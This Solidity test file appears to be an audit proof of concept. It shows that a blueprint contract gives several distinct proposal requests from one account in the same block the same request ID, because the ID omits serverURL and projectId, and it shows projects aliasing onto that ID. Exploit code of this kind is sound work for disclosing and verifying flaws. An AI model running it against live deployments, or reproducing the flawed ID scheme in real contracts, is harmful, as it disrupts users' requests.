// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L00_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Attacker is a normal EOA user (we hold its key so we can also use the gasless flow)
        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);

        // ===== Hypothesis L00: same-EOA proposal request collision with differing serverURL =====
        string memory param = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3VnaHB1dCI6MjB9";
        bytes32 project1 = keccak256("attacker-project-one");
        bytes32 project2 = keccak256("attacker-project-two");
        bytes32 project3 = keccak256("attacker-project-three");
        bytes32 project4 = keccak256("attacker-project-four");
        string memory url1 = "https://server-one.crestal.network";
        string memory url2 = "https://server-two.crestal.network";
        string memory url3 = "https://server-three.crestal.network";
        string memory url4 = "https://server-four.crestal.network";

        // Two legitimate, DISTINCT proposal requests (different projectId AND different serverURL)
        // submitted by the same user within the same block (same block.timestamp).
        vm.startPrank(attacker);
        bytes32 rid1 = blueprint.createProjectIDAndProposalRequest(project1, param, url1);
        bytes32 rid2 = blueprint.createProjectIDAndProposalRequest(project2, param, url2);
        vm.stopPrank();

        // A third distinct request via the gasless/relayer flow, same signer, same block:
        // anyone can relay it, the request still belongs to the same user.
        bytes32 digest = blueprint.getRequestProposalDigest(project3, param, url3);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        bytes32 rid3 = blueprint.createProjectIDAndProposalRequestWithSig(project3, param, url3, sig);

        // All three calls succeeded (no revert), yet they derived the SAME requestID, because
        // requestID = keccak256(block.timestamp, userAddress, base64RecParam, chainid)
        // omits both serverURL and projectId.
        assertTrue(rid1 != bytes32(0), "first request failed");
        assertTrue(rid2 != bytes32(0), "second request failed");
        assertTrue(rid3 != bytes32(0), "third request failed");
        assertTrue(rid1 == rid2, "requestIDs are unique - no collision, claim not reproduced");
        assertTrue(rid1 == rid3, "gasless requestID did not collide - claim not reproduced");

        // Broken core invariant: distinct legitimate requests must never share an ID.
        _impact("broken_invariant", 1);
        _impact("proposal_request_id_collision", 1);
        _impact("distinct_requests_same_id", 3);

        // Onchain aliasing: three different projects (three different server endpoints) all
        // point at the identical requestProposalID, so the requests are indistinguishable by
        // the only ID the protocol and backend expose.
        (, bytes32 req1,) = blueprint.getProjectInfo(project1);
        (, bytes32 req2,) = blueprint.getProjectInfo(project2);
        (, bytes32 req3,) = blueprint.getProjectInfo(project3);
        assertTrue(req1 == rid1, "project1 does not alias to collided requestID");
        assertTrue(req2 == rid1, "project2 does not alias to collided requestID");
        assertTrue(req3 == rid1, "project3 does not alias to collided requestID");

        // The user's latest-request pointer is also overwritten/aliased: only one of the
        // three requests is reachable through it, the other two can never be finalized
        // separately because every piece of per-request state is keyed by the same ID.
        assertTrue(blueprint.getLatestProposalRequestID(attacker) == rid1, "latest requestID not aliased");

        // A brand-new project created in the same block with the same payload is silently
        // aliased onto the already-used requestID: the protocol accepts it and stores the
        // duplicate ID as that project's requestProposalID, so the backend cannot tell the
        // requests apart and only one can ever be finalized.
        vm.prank(attacker);
        bytes32 rid4 = blueprint.createProjectIDAndProposalRequest(project4, param, url4);
        assertTrue(rid4 == rid1, "fourth request did not collide");
        (, bytes32 req4,) = blueprint.getProjectInfo(project4);
        assertTrue(req4 == rid1, "project4 not aliased to collided requestID");
    }
}

